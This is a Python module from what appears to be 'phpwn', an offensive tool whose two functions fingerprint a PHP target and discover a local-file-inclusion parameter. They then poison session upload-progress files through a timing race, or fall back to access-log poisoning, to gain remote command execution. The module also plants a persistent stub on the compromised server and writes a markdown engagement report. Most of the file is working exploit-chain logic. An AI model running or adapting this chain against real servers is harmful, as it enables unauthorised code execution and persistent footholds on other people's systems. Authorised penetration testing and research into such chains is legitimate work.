# -*- coding: utf-8 -*-
#
# phpwn — the two flows: prepare and run_exploit
# © 2026 notnomoro — MIT — https://github.com/notnomoro/phpwn
#
"""The two flows every subcommand reuses.

``prepare``    — fingerprint + sink discovery (probe, diagnose, scan).
``run_exploit``— prepare, then the race, the stub and the first command or
                 PHP block (exploit, shell, revshell, scan --exploit).

Keeping them here means the CLI never duplicates the "is there a sink?"
decision, and the evidence directory always looks the same.
"""

from __future__ import annotations

import time

from . import discovery, payloads, recon
from .chain import Chain, Evidence
from .http import HttpClient
from .models import Result


def prepare(target, opts, log, evidence: Evidence) -> tuple:
    """Fingerprint + discovery. Returns (Result, info-dict)."""
    client = HttpClient(opts)
    if opts.proxy:
        log.detail(f"proxy        {opts.proxy}")
    res = recon.fingerprint(client, target, log)
    if res.error:
        return res, {}
    res.upload_progress = recon.probe_upload_progress(client, target, opts)
    if res.upload_progress:
        res.php_detected = True
    info = recon.fetch_phpinfo(client, target, log)
    if info.get("session_name"):
        opts.session_name = info["session_name"]
    if info.get("progress_name"):
        opts.progress_name = info["progress_name"]
    if info.get("progress_enabled") is False and not opts.force:
        res.notes.append("session.upload_progress.enabled = Off")
        res.error = ("session.upload_progress is disabled: the chain cannot run "
                     "(use --force to try anyway)")
        log.error(res.error)
        return res, {"info": info}
    if info.get("disabled"):
        res.notes.append("disable_functions: " + info["disabled"])
        blocked = [f for f in ("system", "exec", "shell_exec", "passthru",
                               "popen", "proc_open")
                   if f in info["disabled"].lower()]
        if len(blocked) == 6:
            log.warn("system, exec, shell_exec, passthru, popen and proc_open "
                     "are all disabled: use --php, not a shell command")
            res.notes.append("shell functions disabled: --php still works")
    if info.get("open_basedir"):
        res.notes.append("open_basedir: " + info["open_basedir"])
        path = info.get("save_path", "")
        if path and not path.startswith(info["open_basedir"].split(":")[0]):
            log.warn("open_basedir may hide the session path from the include")

    params, confirmed = discover_lfi(client, target, opts, log)
    res.params = params
    res.lfi_verified = bool(confirmed)
    res.lfi_param = confirmed or (params[0] if params else "")
    if opts.report:
        res.framework = opts.report.framework
        res.sink = opts.report.sink
        res.sink_note = opts.report.note
        res.hints = list(opts.report.hints)
        res.param_report = opts.report.to_dict()
        if opts.report.os:
            res.os = opts.report.os
        if res.framework:
            res.notes.append(f"framework: {res.framework}")
        if res.sink == "none":
            res.notes.append("no parameter reacted to a file path")
    if info.get("save_path"):
        res.session_path = info["save_path"] + (
            f" (depth {info['depth']})" if info.get("depth") else "")
    if not res.os and info.get("system_os"):
        res.os = info["system_os"]
        log.detail(f"os           {res.os} (by phpinfo)")
    info["os"] = res.os
    return res, info


def discover_lfi(client, target, opts, log) -> tuple:
    """Return (ordered parameters, confirmed parameter or '').

    The parameter is only called confirmed when a file read is reproduced;
    "reactive" means the response changed but the include was not proven, and
    "none" means the router ignores every candidate, which is the normal case
    on API front controllers.
    """
    report = discovery.analyze(client, target, opts, log)
    opts.report = report

    if report.sink == "confirmed":
        log.ok(f"LFI confirmed: {report.confirmed_param}=<path> reads files")
    elif report.sink == "reactive":
        log.warn(f"parameter {report.confirmed_param!r} reacts, "
                 f"but file reads were not proven")
    else:
        log.warn("no parameter reacted: the target probably has no include() sink")
        for hint in report.hints[:3]:
            log.detail("hint: " + hint)

    ordered = report.ordered()
    if not ordered:
        ordered = list(discovery.GENERIC_PARAMS)
    return ordered, report.confirmed_param if report.sink != "none" else ""


def run_exploit(target, opts, log, evidence: Evidence) -> Result:
    started = time.time()
    log.phase(1, 3, "DISCOVER", "fingerprint and sink matrix",
              colour="cyan")
    res, info = prepare(target, opts, log, evidence)
    if res.error:
        res.elapsed = time.time() - started
        return res
    chain = Chain(HttpClient(opts), target, opts, log, evidence)
    chain.configure(res.params, info)
    if opts.dry_run:
        param = chain.win_param or (res.params[0] if res.params else "page")
        path = chain.paths[0] if chain.paths else "/tmp/sess_{sid}"
        res.method = "dry-run"
        res.output = (
            f"POST {target.url}\n"
            f"  multipart {opts.progress_name}=<php block> + file field\n"
            f"  slow body: {opts.rounds} x {opts.window}s, {opts.chunk_bytes}B "
            f"chunks\n"
            + (f"  via proxy {opts.proxy}\n" if opts.proxy else "")
            + "GET  "
            + (discovery.template_url(target, opts, param, path)
               if opts.inject else target.merge({param: path}))
        ).replace("%7Bsid%7D", "{sid}").replace("%7Bd0%7D", "{d0}") \
         .replace("%7Bd1%7D", "{d1}")
        res.elapsed = time.time() - started
        return res

    if not res.php_detected:
        res.error = ("target does not look like PHP "
                     "(no PHP header, version or session)")
        res.elapsed = time.time() - started
        return res
    if res.verdict == "patched":
        log.warn(f"target reports PHP {res.php_version} ({res.verdict_note}); "
                 f"attempting anyway")

    log.phase(2, 3, "POISON",
              f"{opts.rounds} window(s) x {opts.window:.0f}s",
              colour="orange")
    if opts.php:
        output = chain.run_php(opts.php)
        res.method = "session (php)"
    else:
        output = chain.run(opts.command)
        res.method = "session"
    if output is None and opts.fallback:
        log.step("session chain missed; trying access-log poisoning")
        output = chain.log_poison(command=opts.command, php=opts.php)
        res.method = "log" + (" (php)" if opts.php else "")
    if output is None:
        res.error = "no command output (no usable LFI, or every window missed)"
        res.elapsed = time.time() - started
        return res

    log.phase(3, 3, "EXECUTE", "stub and command output", colour="lime")
    res.rce = True
    res.output = output.strip()
    res.lfi_param = chain.win_param or res.lfi_param
    res.session_path = chain.win_path or res.session_path
    res.stub = chain.plant_stub() or ""
    if opts.clean and res.stub:
        chain.remove_stub(res.stub)
        res.notes.append("stub removed")
        res.stub = ""
    res.chain = chain
    res.elapsed = time.time() - started
    return res


def summary_md(res: Result, commands: list) -> str:
    """A markdown fragment per run, ready to paste into an engagement report."""
    lines = [
        f"# phpwn — {res.target}",
        "",
        f"- fecha: {time.strftime('%Y-%m-%d %H:%M:%S')}",
        f"- servidor: {res.server or '?'}",
        f"- php: {res.php_version or '?'} ({res.verdict}: {res.verdict_note})",
    ]
    if res.os:
        lines.append(f"- os: {res.os}")
    if res.framework:
        lines.append(f"- framework: {res.framework}")
    lines += [
        f"- sink: {res.sink}"
        + (f" ({res.lfi_param})" if res.lfi_param else ""),
        f"- rce: {'sí — ' + res.method if res.rce else 'no'}",
    ]
    if res.stub:
        lines.append(f"- stub: `{res.stub}` "
                     "(bórralo al terminar: `.cleanup` o rm)")
    if commands:
        lines.append("")
        lines.append("## Comandos")
        for command, output in commands:
            lines.append("")
            lines.append(f"### `{command}`")
            lines.append("")
            lines.append("```")
            lines.append((output or "").rstrip() or "(sin salida)")
            lines.append("```")
    if res.error:
        lines += ["", f"## Error", "", res.error]
    lines.append("")
    return "\n".join(lines)
